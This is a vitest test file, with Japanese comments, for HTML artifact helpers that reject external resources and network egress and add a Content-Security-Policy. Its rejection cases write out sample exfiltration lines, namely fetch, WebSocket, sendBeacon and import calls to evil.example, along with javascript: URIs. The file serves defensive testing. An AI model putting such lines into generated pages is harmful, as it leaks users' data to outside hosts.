/**
 * @license
 * Copyright 2025 Google LLC
 * SPDX-License-Identifier: Apache-2.0
 */

import { describe, it, expect } from 'vitest';
import {
  MAX_ARTIFACT_BYTES,
  sanitizeArtifactTitle,
  validateSelfContained,
  wrapArtifactHtml,
  byteLength,
} from './html.js';

// 【補足】このファイルの役割: html.ts（アーティファクト HTML のヘルパー群）のテスト。
// artifact-tool.ts が公開前に次の順で使う:
//   1. validateSelfContained(): LLM が書いた HTML フラグメントが「自己完結」しているか検査する
//      （外部リソースの読み込みや外部への通信、javascript: URI を含まないか）
//   2. wrapArtifactHtml(): フラグメントを <!doctype html> 付きの完全な文書に包み、
//      CSP（Content-Security-Policy）で通信を遮断する
// 自己完結の検査はセキュリティ（公開ページから外部へのデータ送信の防止）と、
// オフラインでも表示が崩れないことの両方のために重要。誤検出（正当な入力を拒否）しないことも検証する。
describe('artifact html helpers', () => {
  describe('MAX_ARTIFACT_BYTES', () => {
    it('is 16 MB', () => {
      expect(MAX_ARTIFACT_BYTES).toBe(16 * 1024 * 1024);
    });
  });

  // 【補足】タイトルの整形: 連続空白・改行を 1 つの空白にまとめて前後を削る、空なら既定値 'Artifact'、
  // 長すぎるものは 120 文字に切り詰める（<title> やファイル一覧の表示が崩れないように）。
  describe('sanitizeArtifactTitle', () => {
    it('collapses whitespace and trims', () => {
      expect(sanitizeArtifactTitle('  PR   walkthrough\n ')).toBe(
        'PR walkthrough',
      );
    });
    it('falls back to a default when empty/undefined', () => {
      expect(sanitizeArtifactTitle(undefined)).toBe('Artifact');
      expect(sanitizeArtifactTitle('   ')).toBe('Artifact');
    });
    it('clamps very long titles', () => {
      expect(sanitizeArtifactTitle('x'.repeat(500)).length).toBe(120);
    });
  });

  // 【補足】validateSelfContained は問題なければ null、問題があれば理由のメッセージ文字列を返す。
  describe('validateSelfContained', () => {
    // 【補足】インラインの style / script を含む body だけのフラグメントは許可される。
    it('accepts an inline, body-only fragment', () => {
      const ok = `<h1>Hello</h1><style>.a{color:red}</style><script>const x=1;</script>`;
      expect(validateSelfContained(ok)).toBeNull();
    });

    // 【補足】data: URI（画像などをファイル内に Base64 で埋め込む方式）は外部通信しないので許可。
    // canvas から画像データを生成するようなローカル完結のスクリプトも許可。
    it('accepts data: URI assets', () => {
      const ok = `<img src="data:image/png;base64,iVBOR=" alt="x">`;
      expect(validateSelfContained(ok)).toBeNull();
    });

    it('accepts scripts that generate image data locally', () => {
      expect(
        validateSelfContained(
          '<canvas id="c"></canvas><script>const img = new Image(); img.src = document.querySelector("#c").toDataURL();</script>',
        ),
      ).toBeNull();
    });

    // 【補足】誤検出防止のための回帰テスト群。Blob URL・toDataURL・相対 URL の生成、
    // 文字列連結で組み立てる img タグ、alt 属性内の "src=" という文字、data: への fetch、
    // エスケープ済みのコードサンプル、data: の @import、空の src などは外部通信ではないので許可されるべき。
    it.each([
      '<script>const u = URL.createObjectURL(blob)</script>',
      '<script>canvas.toDataURL("image/png")</script>',
      '<script>new URL("./data", document.baseURI)</script>',
      '<script>URL.revokeObjectURL(u)</script>',
      "<script>o.innerHTML = '<img src=\"' + dataUrl + '\">'</script>",
      '<img alt="Set src=x in the config" src="data:image/png;base64,iVBOR=">',
      '<script>fetch("data:application/json,{}")</script>',
      '<pre><code>fetch(&quot;/api/users&quot;)</code></pre>',
      '<style>@import url(data:text/css;base64,Ym9keXt9);</style>',
      '<img src="" alt="placeholder">',
    ])('preserves existing self-contained input support: %s', (html) => {
      expect(validateSelfContained(html)).toBeNull();
    });

    // 【補足】<a href> の外部リンクは、ユーザーがクリックしたときだけ遷移する（自動で読み込まない）ので許可。
    it('accepts external hyperlinks', () => {
      const ok = `<a href="https://github.com/QwenLM/qwen-code/pull/1">PR</a>`;
      expect(validateSelfContained(ok)).toBeNull();
    });

    it('allows document tags mentioned in a leading comment or body text', () => {
      // Regression: the wrapper check looks only at the start (after leading
      // comments), so mentioning these tags in a comment or escaped code
      // sample must not be falsely rejected.
      // 回帰テスト: 文書ラッパー（<html> 等）の検査は先頭（先頭のコメントを除いた位置）だけを見るので、
      // コメント内やエスケープ済みのコード例でこれらのタグに言及しても誤って拒否してはならない。
      const ok = `<!-- body-only fragment: no <html>/<head>/<body> --><p>Use the &lt;body&gt; element</p><pre><code>&lt;html&gt;</code></pre>`;
      expect(validateSelfContained(ok)).toBeNull();
    });

    it('rejects an empty fragment', () => {
      expect(validateSelfContained('   ')).toMatch(/empty/i);
    });

    // 【補足】先頭が <!doctype> / <html> / <head> のものは完全な文書とみなして拒否
    // （包むのはツール側の役割で、二重に包むと壊れた HTML になるため）。
    it.each([
      ['<!doctype html><p>x</p>', /full-document/i],
      ['<html><body>x</body></html>', /full-document/i],
      ['<head><title>x</title></head>', /full-document/i],
    ])('rejects full-document wrapper %s', (frag, re) => {
      expect(validateSelfContained(frag)).toMatch(re);
    });

    // 【補足】外部リソースを自動で読み込む属性（script src・link href・srcset・poster、
    // HTML エスケープされた引用符の src、プロトコル省略の "//host"）を拒否する。
    it.each([
      '<script src="https://cdn.example.com/x.js"></script>',
      '<link rel="stylesheet" href="https://fonts.example.com/x.css">',
      '<img srcset="https://cdn.example.com/a.png 1x">',
      '<img src=&quot;https://cdn.example.com/a.png&quot;>',
      '<img src="//cdn.example.com/a.png">',
      '<video poster="https://cdn.example.com/poster.png"></video>',
      '<script src="http://evil/x.js"></script>',
    ])('rejects external resource %s', (frag) => {
      expect(validateSelfContained(frag)).toMatch(/self-contained/i);
    });

    // 【補足】CSS 経由の外部読み込み（@import、url()、@font-face）も拒否する。
    it.each([
      '<style>@import url(https://fonts.example.com/f.css);</style>',
      '<style>@import "https://fonts.example.com/f.css";</style>',
      '<style>body{background:url("https://cdn/x.png")}</style>',
      '<style>@font-face{src:url(//cdn/f.woff2)}</style>',
    ])('rejects external CSS %s', (frag) => {
      expect(validateSelfContained(frag)).toMatch(/self-contained/i);
    });

    // 【補足】スクリプトからの外部通信（egress）を拒否する: fetch・WebSocket・XMLHttpRequest・
    // 動的 import・window.open・location 遷移・sendBeacon・meta refresh。
    // ページ内のデータを外部サーバーへ送り出す（情報漏えい）経路を塞ぐため。
    it.each([
      '<script>fetch("https://evil.example/upload")</script>',
      '<script>new WebSocket("wss://evil.example/ws")</script>',
      '<script>XMLHttpRequest("https://evil.example/x")</script>',
      '<script>import("https://evil.example/x.js")</script>',
      '<script>window.open("https://evil.example")</script>',
      '<script>location.assign("https://evil.example")</script>',
      '<script>navigator.sendBeacon("https://evil.example", "x")</script>',
      '<meta http-equiv="refresh" content="0; url=https://evil.example">',
    ])('rejects browser network egress %s', (frag) => {
      expect(validateSelfContained(frag)).toMatch(/self-contained/i);
    });

    // 【補足】javascript: URI（リンククリックで任意スクリプトを実行する）を、エスケープ表記も含めて拒否する。
    it.each([
      '<a href="javascript:alert(1)">click</a>',
      '<a href=&quot;javascript:alert(1)&quot;>click</a>',
    ])('rejects javascript URIs %s', (frag) => {
      expect(validateSelfContained(frag)).toMatch(/javascript: URI/i);
    });
  });

  // 【補足】フラグメントを完全な HTML 文書に包む処理の検証。
  describe('wrapArtifactHtml', () => {
    it('produces a complete document with doctype, title and body', () => {
      const html = wrapArtifactHtml('<h1>Hi</h1>', 'My Page');
      expect(html).toMatch(/^<!doctype html>/i);
      expect(html).toContain('<title>My Page</title>');
      expect(html).toContain('<h1>Hi</h1>');
      expect(html).toContain('viewport');
    });

    // 【補足】CSP（Content-Security-Policy: ブラウザに許可するリソース取得元を宣言する仕組み）で
    // 通信・フォーム送信・<base> 変更・iframe への埋め込みを禁止し、sandbox でスクリプトのみ許可すること。
    // validateSelfContained の静的検査をすり抜けた通信もブラウザ側で止める多層防御（defense in depth）。
    it('adds a CSP that blocks network egress', () => {
      const html = wrapArtifactHtml('<p>x</p>', 'My Page');
      expect(html).toContain('Content-Security-Policy');
      expect(html).toContain("connect-src 'none'");
      expect(html).toContain("default-src 'none'");
      expect(html).toContain("form-action 'none'");
      expect(html).toContain("base-uri 'none'");
      expect(html).toContain("frame-ancestors 'none'");
      expect(html).toContain('sandbox allow-scripts');
    });

    // 【補足】タイトル中の < > & を HTML エスケープすること（タイトル経由の HTML 注入を防ぐ）。
    it('escapes the title', () => {
      const html = wrapArtifactHtml('<p>x</p>', 'a<b>&c');
      expect(html).toContain('<title>a&lt;b&gt;&amp;c</title>');
    });

    it('uses the default title when none given', () => {
      expect(wrapArtifactHtml('<p>x</p>', undefined)).toContain(
        '<title>Artifact</title>',
      );
    });
  });

  describe('byteLength', () => {
    // 【補足】文字数ではなく UTF-8 のバイト数を数えること（中国語・日本語は 1 文字 3 バイト）。
    // サイズ上限 MAX_ARTIFACT_BYTES はバイト単位なので、文字数で比較すると上限を超えてしまう。
    it('counts UTF-8 bytes', () => {
      expect(byteLength('abc')).toBe(3);
      expect(byteLength('你好')).toBe(6);
    });
  });
});
